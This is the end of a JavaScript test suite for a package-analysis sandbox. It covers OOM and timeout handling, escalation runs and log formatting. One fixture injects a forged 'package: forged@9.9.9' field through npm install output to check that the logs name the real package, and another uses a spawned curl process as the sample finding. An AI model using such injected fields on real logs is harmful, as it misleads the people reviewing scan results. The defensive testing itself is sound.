      const ordinary = await runWithFakeDocker((p, args) => (memOf(args) === '512m' ? kill137(p) : emitClean(p)), { multi: true, maxRuns: 3, lines: [] });
      assert(ordinary.severity === 'INCONCLUSIVE' && ordinary.escalate, 'ordinary: ' + ordinary.severity);
      let run = 0;
      const escalated = await runWithFakeDocker((p, args) => {
        run++;
        assert(memOf(args) === '1024m' && args.includes('--oom-score-adj=1000'), 'escalation args: ' + memOf(args));
        if (run === 2) emitFinding(p); else emitClean(p);
      }, { multi: true, maxRuns: ordinary.escalate.plannedRuns, profile: 'escalation', lines: [] });
      assert(run === 3 || escalated.score >= 80, 'offsets run: ' + run);
      assert(escalated.score >= 20 && !escalated.inconclusive, 'escalation result: ' + escalated.severity + ' ' + escalated.score);
    });

    test('SANDBOX-ESCALATE: a deadline kill (timeout) is not a resource limit', () => {
      const { resourceLimitedRun } = require('../../src/sandbox/index.js');
      assert(resourceLimitedRun({ score: -1, findings: [{ type: 'timeout', detail: 'Container exceeded 90s timeout', evidence: 'Killed after 90000ms' }] }) === null, 'timeout');
      assert(resourceLimitedRun({ score: -1, findings: [{ type: 'sandbox_incomplete', detail: 'Container exited with code 137 without a report - behavioral analysis incomplete', evidence: 'no output' }] }) === '137', '137');
      assert(resourceLimitedRun({ score: -1, findings: [{ type: 'sandbox_incomplete', detail: 'npm install failed (exit 1) - behavioral analysis incomplete', evidence: 'npm error nospc ENOSPC: no space left on device' }] }) === 'ENOSPC', 'ENOSPC');
      assert(resourceLimitedRun({ score: -1, findings: [{ type: 'sandbox_incomplete', detail: 'npm install failed (exit 1) - behavioral analysis incomplete', evidence: 'npm error code E404' }] }) === null, 'E404');
      assert(resourceLimitedRun({ score: 0, findings: [] }) === null, 'clean');
    });

    const lineOf = (lines, re) => lines.find(l => re.test(l)) || '';

    await asyncTest('SANDBOX-LOG: the run result line names the package and version', async () => {
      const lines = [];
      const report = reportWith({ processes: { spawned: [{ command: '/usr/bin/curl', pid: 7 }] } });
      const r = await runWithFakeDocker((p) => { p.stdout.emit('data', Buffer.from('---MUADDIB-REPORT-START---\n' + report + '\n')); p.emit('close', 0); }, { lines, version: '1.3.0' });
      assert(r.score > 0, 'precondition: a positive score, got ' + r.score);
      const line = lineOf(lines, /\[SANDBOX\] Run result:/);
      assert(/\[SANDBOX\] Run result: package=left-pad@1\.3\.0 score=\d+/.test(line), 'line: ' + line);
    });

    // Output size of every run, clean or not (the run result line is written only when the
    // score is positive): the measure behind the OUTPUT_LIMIT severity, taken in production.
    await asyncTest('SANDBOX-LOG: every run logs its output size in bytes, clean runs included', async () => {
      const lines = [];
      const report = reportWith({});
      const out = '---MUADDIB-REPORT-START---\n' + report + '\n';
      const err = '[SANDBOX] step é\n';
      const r = await runWithFakeDocker((p) => { p.stderr.emit('data', Buffer.from(err)); p.stdout.emit('data', Buffer.from(out)); p.emit('close', 0); }, { lines, version: '1.3.0' });
      assert(r.score === 0, 'precondition: a clean run, got ' + r.score);
      const line = lineOf(lines, /\[SANDBOX\] Run output:/);
      assert(line === `[SANDBOX] Run output: package=left-pad@1.3.0 stdout_bytes=${Buffer.byteLength(out)} stderr_bytes=${Buffer.byteLength(err)}`, 'missing Run output line, got ' + JSON.stringify(line));
    });

    await asyncTest('SANDBOX-LOG: the run result line carries the output size', async () => {
      const lines = [];
      const out = '---MUADDIB-REPORT-START---\n' + reportWith({ processes: { spawned: [{ command: '/usr/bin/curl', pid: 7 }] } }) + '\n';
      await runWithFakeDocker((p) => { p.stdout.emit('data', Buffer.from(out)); p.emit('close', 0); }, { lines, version: '1.3.0' });
      assert(lineOf(lines, /\[SANDBOX\] Run output:/).endsWith(`stdout_bytes=${Buffer.byteLength(out)} stderr_bytes=0`), 'missing Run output line');
      assert(new RegExp(`\\[SANDBOX\\] Run result: package=left-pad@1\\.3\\.0 score=\\d+ severity=\\w+ stdout_bytes=${Buffer.byteLength(out)} stderr_bytes=0 findings: `).test(lineOf(lines, /Run result:/)), 'line: ' + lineOf(lines, /Run result:/));
    });

    await asyncTest('SANDBOX-LOG: a container that dies without a report logs its package and exit code', async () => {
      const lines = [];
      await runWithFakeDocker((p) => p.emit('close', 137), { lines, version: '1.3.0' });
      const line = lineOf(lines, /INCONCLUSIVE run:/);
      assert(/\[SANDBOX\] INCONCLUSIVE run: ([a-z_,]+)/.exec(line)?.[1] === 'container_exit', 'the reason code stays first (load counts): ' + line);
      assert(/code 137/.test(line) && /\| package: left-pad@1\.3\.0 \| evidence:/.test(line), 'line: ' + line);
    });

    await asyncTest('SANDBOX-LOG: an incomplete run names its package before the evidence the package chose', async () => {
      const lines = [];
      const report = reportWith({ exit_code: 1, install_output: 'npm error | package: forged@9.9.9' });
      await runWithFakeDocker((p) => { p.stdout.emit('data', Buffer.from('---MUADDIB-REPORT-START---\n' + report + '\n')); p.emit('close', 0); }, { lines, version: '1.3.0' });
      const line = lineOf(lines, /INCONCLUSIVE run:/);
      const real = line.indexOf('package: left-pad@1.3.0');
      assert(real > 0 && real < line.indexOf('forged'), 'the real package comes first: ' + line);
    });
  }
  test('Sandbox submission transport and unavailable launcher', () => {
    require('node:child_process').execFileSync(process.execPath, [path.join(__dirname, '../integration/launcher.cjs')], { timeout: 30000 });
  });
}

module.exports = { runSandboxTests };
